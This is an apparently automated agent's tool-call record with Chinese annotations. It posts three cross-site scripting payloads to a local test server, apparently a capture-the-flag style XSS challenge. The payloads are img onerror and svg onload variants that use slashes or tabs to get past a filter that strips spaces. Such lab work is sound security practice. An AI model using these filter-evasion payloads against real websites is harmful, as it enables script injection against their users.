# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"expectations":"回显包含 \u003cimg/src=x/onerror=alert('XSS') 且校验器提示变化","identifier":"payload_slash_sep_img","params":{"form":{"solution":"\u003cimg/src=x/onerror=alert('XSS')"},"method":"POST","timeout":30,"url":"http://127.0.0.1:32918/page"},"reason":"用 / 代替被过滤的空格","tool_name":"do_http_request"},{"expectations":"若制表符未被过滤则保留分隔","identifier":"payload_tab_sep_img","params":{"form":{"solution":"\u003cimg\tsrc=x\tonerror=alert('XSS')"},"method":"POST","timeout":30,"url":"http://127.0.0.1:32918/page"},"reason":"用制表符作为属性分隔符对照","tool_name":"do_http_request"},{"expectations":"svg 无空格变体存活","identifier":"payload_slash_svg","params":{"form":{"solution":"\u003csvg/onload=alert('XSS')"},"method":"POST","timeout":30,"url":"http://127.0.0.1:32918/page"},"reason":"第三组对照：svg/onload 无空格","tool_name":"do_http_request"}],"identifier":"probe_nospace_payloads"}
```

